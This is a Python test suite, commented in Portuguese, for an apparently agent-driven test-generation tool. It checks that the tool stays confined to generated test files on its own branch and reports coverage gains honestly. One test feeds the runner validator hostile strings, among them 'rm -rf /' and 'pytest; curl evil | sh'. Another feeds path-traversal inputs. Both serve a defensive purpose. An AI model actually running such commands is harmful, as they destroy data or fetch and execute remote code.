#!/usr/bin/env python3
"""Self-check for test generation (PR-6, F3.6).

Sem framework: `python3 tests/test_generation.py`. Exit 0 = tudo passa.

Esta é a única fase em que a skill escreve dentro do projeto avaliado. Os testes
abaixo provam as coisas que ela **não consegue** fazer, que é o que importa:

- não escreve em código-fonte, só em arquivo de teste
- não sobrescreve um teste escrito por uma pessoa
- não escreve fora da branch wbqa/
- não varre os arquivos untracked do usuário para dentro do nosso commit

E uma que ela consegue: provar, com dois números medidos, que o teste gerado cobriu
algo que ninguém cobria.
"""

import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "scripts"))

import _git_workspace as ws  # noqa: E402
import commit_workspace  # noqa: E402
import coverage_delta  # noqa: E402
import setup_workspace  # noqa: E402
import verify_generated  # noqa: E402
import write_generated_test as wgt  # noqa: E402

TS = "20260714-160000"


def _repo() -> Path:
    """Repo git real, com source e um teste escrito por uma pessoa."""
    root = Path(tempfile.mkdtemp(prefix="wbqa_gen_"))
    run = lambda *a: subprocess.run(["git", *a], cwd=root, capture_output=True, check=True)
    run("init", "-q", "-b", "main")
    run("config", "user.email", "t@t.t")
    run("config", "user.name", "t")
    (root / "src").mkdir()
    (root / "tests").mkdir()
    (root / "src" / "pay.py").write_text("def taxa(v):\n    return v * 0.03\n", encoding="utf-8")
    (root / "tests" / "test_pay.py").write_text(
        "# escrito por uma pessoa, com carinho\ndef test_taxa():\n    assert True\n",
        encoding="utf-8")
    (root / "tests" / "conftest.py").write_text("# fixtures do projeto\n", encoding="utf-8")
    run("add", "-A")
    run("commit", "-q", "-m", "inicial")
    return root


def _ws(root: Path) -> None:
    setup_workspace.build_workspace(root, TS)


def _rm(root: Path) -> None:
    shutil.rmtree(root, ignore_errors=True)


def test_escreve_teste_novo_na_arvore_de_testes():
    root = _repo()
    try:
        _ws(root)
        alvo = wgt.write(root, "tests/test_wbqa_pay.py", "tests",
                         "def test_taxa_zero():\n    assert taxa(0) == 0\n", TS, "pay.taxa")

        conteudo = alvo.read_text(encoding="utf-8")
        assert conteudo.startswith(wgt.SENTINEL), "todo arquivo gerado se identifica"
        assert "pay.taxa" in conteudo, "o cabeçalho diz qual hotspot ele ataca"
        assert "test_taxa_zero" in conteudo
    finally:
        _rm(root)


def test_NUNCA_escreve_em_codigo_fonte():
    # A skill diagnostica. Ela não "conserta" o seu código.
    root = _repo()
    try:
        _ws(root)
        try:
            wgt.write(root, "src/pay.py", "src", "taxa = lambda v: v\n", TS)
        except ws.WorkspaceError as exc:
            assert "nome de arquivo de teste" in str(exc)
            assert "return v * 0.03" in (root / "src" / "pay.py").read_text(encoding="utf-8"), \
                "o source do usuário TEM que estar intacto"
            return
        raise AssertionError("escreveu em código-fonte — a skill não conserta código")
    finally:
        _rm(root)


def test_NUNCA_sobrescreve_teste_escrito_por_pessoa():
    root = _repo()
    try:
        _ws(root)
        try:
            wgt.write(root, "tests/test_pay.py", "tests", "def test_novo(): pass\n", TS)
        except ws.WorkspaceError as exc:
            assert "não foi gerado por nós" in str(exc)
            assert "com carinho" in (root / "tests" / "test_pay.py").read_text(encoding="utf-8")
            return
        raise AssertionError("sobrescreveu o teste de uma pessoa")
    finally:
        _rm(root)


def test_pode_sobrescrever_a_propria_geracao_anterior():
    # Rodar a avaliação duas vezes não pode explodir. O sentinel é o que distingue
    # "nosso arquivo de ontem" de "arquivo de alguém".
    root = _repo()
    try:
        _ws(root)
        wgt.write(root, "tests/test_wbqa_pay.py", "tests", "def test_v1(): pass\n", TS)
        wgt.write(root, "tests/test_wbqa_pay.py", "tests", "def test_v2(): pass\n", TS)

        conteudo = (root / "tests" / "test_wbqa_pay.py").read_text(encoding="utf-8")
        assert "test_v2" in conteudo and "test_v1" not in conteudo
    finally:
        _rm(root)


def test_conftest_nao_e_arquivo_de_teste():
    # Sobrescrever o conftest.py de um projeto quebra TODOS os testes dele.
    root = _repo()
    try:
        _ws(root)
        try:
            wgt.write(root, "tests/conftest.py", "tests", "# nosso\n", TS)
        except ws.WorkspaceError as exc:
            assert "nome de arquivo de teste" in str(exc)
            assert "fixtures do projeto" in (root / "tests" / "conftest.py").read_text("utf-8")
            return
        raise AssertionError("sobrescreveu o conftest — quebraria a suíte inteira")
    finally:
        _rm(root)


def test_nao_escreve_fora_da_branch_wbqa():
    root = _repo()
    try:
        try:
            wgt.write(root, "tests/test_wbqa_x.py", "tests", "def test_x(): pass\n", TS)
        except ws.WorkspaceError as exc:
            assert "--write" in str(exc)
            assert not (root / "tests" / "test_wbqa_x.py").exists()
            return
        raise AssertionError("escreveu na branch do usuário")
    finally:
        _rm(root)


def test_traversal_e_recusado():
    root = _repo()
    try:
        _ws(root)
        for veneno in ("../../etc/test_x.py", "/etc/test_x.py", "tests/../src/test_x.py"):
            try:
                wgt.write(root, veneno, "tests", "x\n", TS)
            except ws.WorkspaceError:
                continue
            raise AssertionError(f"aceitou traversal: {veneno}")
    finally:
        _rm(root)


# ── verify: um teste gerado que não roda não é entregável ────────────────────

def test_runner_arbitrario_e_recusado():
    for veneno in ("rm -rf /", "pytest; curl evil | sh", "bash -c whoami",
                   "python -m http.server", "python3 -c import os"):
        try:
            verify_generated.validate_runner(veneno)
        except ws.WorkspaceError:
            continue
        raise AssertionError(f"aceitou runner arbitrário: {veneno!r}")


def test_python_dash_m_pytest_e_aceito_porque_NAO_e_o_mesmo_que_pytest():
    # Regressão de um bug que só o e2e pegou. `python -m pytest` prepende o cwd ao
    # sys.path; o console script `pytest` não. Num projeto com imports enraizados no
    # repo (`from src.pay import ...`), o teste gerado PASSA sob um e nem coleta sob
    # o outro — e era reportado como "defeituoso, descartar". O verificador tem que
    # usar a invocação do PRÓPRIO projeto.
    assert verify_generated.validate_runner("python -m pytest -q") == \
        ["python", "-m", "pytest", "-q"]
    assert verify_generated.validate_runner("pytest -q") == ["pytest", "-q"]


def test_falha_e_ambigua_por_projeto_e_o_contrato_diz_isso():
    # Um teste gerado que falha ou achou um BUG (o achado mais valioso da skill)
    # ou está errado. O script não decide sozinho — ele obriga o agent a ler.
    assert verify_generated.classify(1, "") == "failed"
    assert "LER O CÓDIGO" in verify_generated._action("failed")
    assert "F4.5" in verify_generated._action("failed"), "bug suspeito vai para o refutador"
    assert "Nunca entregar teste vermelho" in verify_generated._action("failed")


def test_teste_que_nem_roda_e_defeito_nosso_nao_achado_do_projeto():
    assert verify_generated.classify(2, "ImportError: no module named foo") == "error"
    assert "descartar" in verify_generated._action("error")
    assert "Não é achado sobre o projeto" in verify_generated._action("error")


# ── commit: não varrer o trabalho do usuário ─────────────────────────────────

def test_commit_nao_arrasta_arquivos_untracked_do_usuario():
    # `git add -A` levaria o .env e o rascunho do usuário para dentro do NOSSO commit.
    root = _repo()
    try:
        _ws(root)
        wgt.write(root, "tests/test_wbqa_pay.py", "tests", "def test_g(): pass\n", TS)
        (root / ".env").write_text("SENHA=hunter2\n", encoding="utf-8")
        (root / "rascunho.py").write_text("# meu rascunho\n", encoding="utf-8")

        resultado = commit_workspace.commit(root, ["tests/test_wbqa_pay.py"], TS)

        assert resultado["committed"] is True
        assert resultado["files"] == ["tests/test_wbqa_pay.py"], \
            f"commitou além do que devia: {resultado['files']}"
        assert resultado["pushed"] is False
        # E o .env do usuário continua fora do git, onde ele o deixou.
        assert ".env" in ws.untracked_files(root)
    finally:
        _rm(root)


def test_commit_recusa_arquivo_que_nao_geramos():
    root = _repo()
    try:
        _ws(root)
        try:
            commit_workspace.commit(root, ["tests/test_pay.py"], TS)
        except ws.WorkspaceError as exc:
            assert "não carrega o cabeçalho" in str(exc)
            return
        raise AssertionError("commitou um arquivo que não é nosso")
    finally:
        _rm(root)


# ── delta: a prova de que valeu a pena ───────────────────────────────────────

def _cov(pct, files):
    return {"coverage_pct": pct, "files": files}


def test_delta_mostra_as_linhas_que_passaram_a_executar():
    antes = _cov(52.0, [{"path": "src/pay.py", "lines_pct": 52.0,
                         "missed_lines": [4, 5, 6, 9], "partial_branch_lines": [4]}])
    depois = _cov(88.0, [{"path": "src/pay.py", "lines_pct": 88.0,
                          "missed_lines": [9], "partial_branch_lines": []}])

    d = coverage_delta.build_delta(antes, depois)

    assert d["global_delta"] == 36.0
    (arquivo,) = d["files_changed"]
    assert arquivo["lines_newly_covered"] == [4, 5, 6], "as linhas que o teste gerado alcançou"
    assert d["lines_newly_covered_total"] == 3
    assert d["regressions"] == []


def test_arquivo_que_nenhum_teste_alcancava_e_reportado_separado():
    # O resultado mais forte possível: código que NENHUM teste importava agora roda.
    # Diluir isso numa média seria esconder a melhor notícia do relatório.
    antes = _cov(50.0, [{"path": "src/a.py", "lines_pct": 50.0, "missed_lines": [2]}])
    depois = _cov(70.0, [
        {"path": "src/a.py", "lines_pct": 50.0, "missed_lines": [2]},
        {"path": "src/orfao.py", "lines_pct": 90.0, "missed_lines": [7]},
    ])

    d = coverage_delta.build_delta(antes, depois)

    assert d["files_newly_reached"] == [{"path": "src/orfao.py", "lines_pct": 90.0}]


def test_regressao_de_cobertura_e_denunciada_nao_escondida():
    antes = _cov(80.0, [{"path": "src/a.py", "lines_pct": 80.0, "missed_lines": [5]}])
    depois = _cov(60.0, [{"path": "src/a.py", "lines_pct": 60.0, "missed_lines": [5, 9]}])

    d = coverage_delta.build_delta(antes, depois)

    assert d["regressions"], "cobertura que CAIU tem que aparecer no relatório"
    assert d["regressions"][0]["lines_regressed"] == [9]
    assert d["global_delta"] == -20.0


def test_formato_sem_detalhe_por_linha_nao_inventa_delta():
    antes = _cov(50.0, [{"path": "a.ts", "lines_pct": 50.0, "missed_lines": None}])
    depois = _cov(70.0, [{"path": "a.ts", "lines_pct": 70.0, "missed_lines": None}])

    d = coverage_delta.build_delta(antes, depois)

    (arquivo,) = d["files_changed"]
    assert arquivo["pct_delta"] == 20.0, "o percentual dá para comparar"
    assert arquivo["lines_newly_covered"] is None, "as linhas, não — e não inventamos"


if __name__ == "__main__":
    tests = [v for k, v in sorted(globals().items()) if k.startswith("test_")]
    for t in tests:
        t()
        print(f"  ok  {t.__name__}")
    print(f"\n{len(tests)} checks, todos passaram")
